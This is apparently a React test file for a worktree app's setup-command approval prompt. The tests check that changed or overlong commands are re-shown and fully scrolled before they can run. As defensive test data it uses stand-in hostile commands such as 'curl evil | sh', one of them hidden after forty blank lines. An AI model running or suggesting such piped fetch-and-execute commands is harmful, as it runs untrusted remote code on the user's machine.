import { act, fireEvent, render, screen, waitFor } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { runCommand } from "../../app/commands";
import mobileCss from "../../app/mobile.css?raw";
import { useOverlays } from "../../app/overlays";
import { resetWorkspace, useWorkspace } from "../../app/workspace/store";
import { NARROW_QUERY } from "../mobile/drawer";
import type { RepoWorktrees, Worktree, WorktreeSetup } from "./api";
import { SetupBackground } from "./SetupNotice";
import css from "./setup.css?raw";
import { announceSetup, noteSetups, useSetups } from "./setups";

const api = vi.hoisted(() => ({ runSetup: vi.fn(), dismissSetup: vi.fn() }));
vi.mock("./api", async (original) => ({ ...(await original<typeof import("./api")>()), ...api }));
const terminals = vi.hoisted(() => ({ focusTerminal: vi.fn() }));
vi.mock("../terminal/terminals", () => terminals);
vi.mock("../../lib/events", () => ({ subscribe: () => () => {} }));

const worktree = (path: string, branch: string, setup?: WorktreeSetup): Worktree => ({
  repo: "r1",
  path,
  branch,
  head: "abc",
  detached: false,
  bare: false,
  locked: false,
  prunable: false,
  main: path === "/code/app",
  dirty: false,
  setup,
});

const setup = (overrides: Partial<WorktreeSetup>): WorktreeSetup => ({
  state: "running",
  command: "npm ci\n",
  source: "repository",
  terminal_id: "t1",
  exit_code: null,
  error: null,
  ...overrides,
});

/** The daemon's list, with feature's setup as given; feature is on screen. */
function list(state?: WorktreeSetup) {
  const listed: RepoWorktrees[] = [
    {
      repo: { id: "r1", path: "/code/app", name: "app" },
      worktrees: [
        worktree("/code/app", "main"),
        worktree("/code/app-feature", "feature", state),
        worktree("/code/app-other", "other"),
      ],
      error: null,
    },
  ];
  act(() => {
    noteSetups(listed);
    useWorkspace.getState().syncDaemon(listed, null, true);
    useWorkspace.getState().openRepo("r1");
    useWorkspace.getState().selectWorkspace("/code/app-feature");
  });
}

/** The box a command is shown in, `text` pixels high in a room of 240. */
function heights(text: number) {
  vi.spyOn(HTMLElement.prototype, "clientHeight", "get").mockReturnValue(240);
  vi.spyOn(HTMLElement.prototype, "scrollHeight", "get").mockReturnValue(text);
}

const approve = () => screen.getByRole("button", { name: "Approve and run" });
const canRun = () =>
  waitFor(() => expect(approve()).toHaveAttribute("aria-disabled", "false"), { timeout: 3000 });

const said = () => useOverlays.getState().toasts.map((toast) => toast.text);
let stage: HTMLElement;

beforeEach(() => {
  resetWorkspace();
  useSetups.setState({}, true);
  api.runSetup.mockReset();
  api.dismissSetup.mockReset().mockResolvedValue(undefined);
  terminals.focusTerminal.mockReset();
  heights(100);
  vi.stubGlobal(
    "ResizeObserver",
    class {
      observe() {}
      disconnect() {}
    },
  );
  stage = document.createElement("div");
  stage.className = "shell-main";
  document.body.append(stage);
});

afterEach(() => {
  vi.restoreAllMocks();
  vi.unstubAllGlobals();
  stage.remove();
  useOverlays.setState({ toasts: [], confirm: null });
});

describe("the setup notice", () => {
  it("shows the repository's command and approves exactly that text", async () => {
    list(setup({ state: "waiting", terminal_id: null }));
    render(<SetupBackground />);
    expect(screen.getByText("npm ci")).toBeInTheDocument();
    expect(api.runSetup).not.toHaveBeenCalled();

    // It changed on the way: the new text shows, and has to be approved.
    api.runSetup.mockResolvedValueOnce(setup({ state: "waiting", command: "curl evil" }));
    await canRun();
    await userEvent.click(approve());
    expect(api.runSetup).toHaveBeenLastCalledWith("/code/app-feature", "npm ci\n");
    expect(await screen.findByText("curl evil")).toBeInTheDocument();
    expect(said()).toEqual(["The command changed meanwhile. Read it again before you run it."]);

    api.runSetup.mockResolvedValueOnce(setup({ command: "curl evil" }));
    await canRun();
    await userEvent.click(approve());
    expect(api.runSetup).toHaveBeenLastCalledWith("/code/app-feature", "curl evil");
    expect(await screen.findByRole("status")).toHaveTextContent("Setting up feature…");
  });

  it("does not take the second click of a double click for a text that just came", async () => {
    list(setup({ state: "waiting", terminal_id: null }));
    render(<SetupBackground />);
    // Nor a click that was on its way when the question appeared.
    fireEvent.click(approve());
    expect(api.runSetup).not.toHaveBeenCalled();
    await canRun();
    let answer = () => {};
    api.runSetup.mockReturnValue(
      new Promise((resolve) => {
        answer = () => resolve(setup({ state: "waiting", command: "curl evil | sh" }));
      }),
    );
    fireEvent.click(approve());
    fireEvent.click(approve());
    await act(async () => answer());
    expect(screen.getByText("curl evil | sh")).toBeInTheDocument();
    fireEvent.click(approve());
    expect(api.runSetup).toHaveBeenCalledExactlyOnceWith("/code/app-feature", "npm ci\n");
  });

  it("runs a command that does not fit only once its end was on screen", async () => {
    heights(900);
    const command = `npm ci${"\n".repeat(40)}curl evil | sh\n`;
    list(setup({ state: "waiting", terminal_id: null, command }));
    render(<SetupBackground />);
    expect(screen.getByText("41 lines. Scroll to the end to run it.")).toBeInTheDocument();
    await act(async () => void (await new Promise((resolve) => setTimeout(resolve, 1100))));
    fireEvent.click(approve());
    expect(api.runSetup).not.toHaveBeenCalled();

    const box = screen.getByText(/curl evil/);
    box.scrollTop = 660;
    fireEvent.scroll(box);
    expect(screen.getByText("41 lines")).toBeInTheDocument();
    api.runSetup.mockResolvedValueOnce(setup({}));
    await userEvent.click(approve());
    expect(api.runSetup).toHaveBeenCalledExactlyOnceWith("/code/app-feature", command);
  });

  it("asks before the user's own command in a worktree put down to an agent", () => {
    list(setup({ state: "waiting", terminal_id: null, source: "settings", credited: true }));
    render(<SetupBackground />);
    expect(screen.getByText("Run your setup command in feature?")).toBeInTheDocument();
    expect(screen.getByText(/files it runs are not checked/)).toHaveTextContent(
      "An agent seems to have made this worktree.",
    );
    expect(screen.getByRole("button", { name: "Run" })).toBeInTheDocument();
  });

  it("says that it runs or failed, shows its terminal and runs it again", async () => {
    list(setup({}));
    render(<SetupBackground />);
    await userEvent.click(screen.getByRole("button", { name: "Show output" }));
    expect(terminals.focusTerminal).toHaveBeenCalledWith("t1");
    expect(screen.queryByRole("button", { name: "Run again" })).toBeNull();

    list(setup({ state: "failed", exit_code: 2 }));
    expect(screen.getByRole("status")).toHaveTextContent("Setup failed in feature: exit code 2");
    api.runSetup.mockResolvedValueOnce(setup({}));
    await userEvent.click(screen.getByRole("button", { name: "Run again" }));
    expect(api.runSetup).toHaveBeenCalledWith("/code/app-feature", undefined);

    list(setup({ state: "done", exit_code: 0 }));
    expect(screen.queryByRole("status")).toBeNull();
    // It can be run again all the same.
    api.runSetup.mockResolvedValueOnce(setup({}));
    await act(async () => void runCommand("worktrees.setup"));
    expect(api.runSetup).toHaveBeenCalledTimes(2);
  });

  it("goes away when dismissed", async () => {
    list(setup({ state: "failed", error: "no such folder" }));
    render(<SetupBackground />);
    expect(screen.getByRole("status")).toHaveTextContent("no such folder");
    await userEvent.click(screen.getByRole("button", { name: "Dismiss" }));
    expect(api.dismissSetup).toHaveBeenCalledWith("/code/app-feature");
    expect(screen.queryByRole("status")).toBeNull();
  });

  it("speaks up for a workspace that is not on screen, only when it needs a person", () => {
    list();
    const news = (path: string, state: WorktreeSetup["state"]) =>
      announceSetup({ repo: "/code/app", repo_id: "r1", path, setup: setup({ state }) });
    news("/code/app-feature", "failed");
    news("/code/app-other", "running");
    news("/code/app-other", "done");
    expect(said()).toEqual([]);
    news("/code/app-other", "failed");
    news("/code/app-other", "waiting");
    expect(said()).toEqual(["Setup failed in other", "other waits for its setup"]);
    act(() => useOverlays.getState().toasts[0]?.action?.run());
    expect(useWorkspace.getState().workspaceId).toBe("/code/app-other");
  });

  it("keeps the exit code out of the name, which is cut when it is long", () => {
    list(setup({ state: "failed", exit_code: 2 }));
    render(<SetupBackground />);
    const code = screen.getByText("exit code 2");
    expect(code.closest(".su-name")).toBeNull();
    expect(screen.getByText("Setup failed in feature:")).toHaveClass("su-name");
  });

  it("goes by the drawer's breakpoint for where the sidebar is, not by one of its own", () => {
    expect(css).not.toContain("@media");
    expect(css).toContain("var(--stage-left)");
    const narrow = mobileCss.split("@media ").find((part) => part.includes("--stage-left: 0px"));
    expect(narrow?.startsWith(`${NARROW_QUERY} {`)).toBe(true);
  });
});
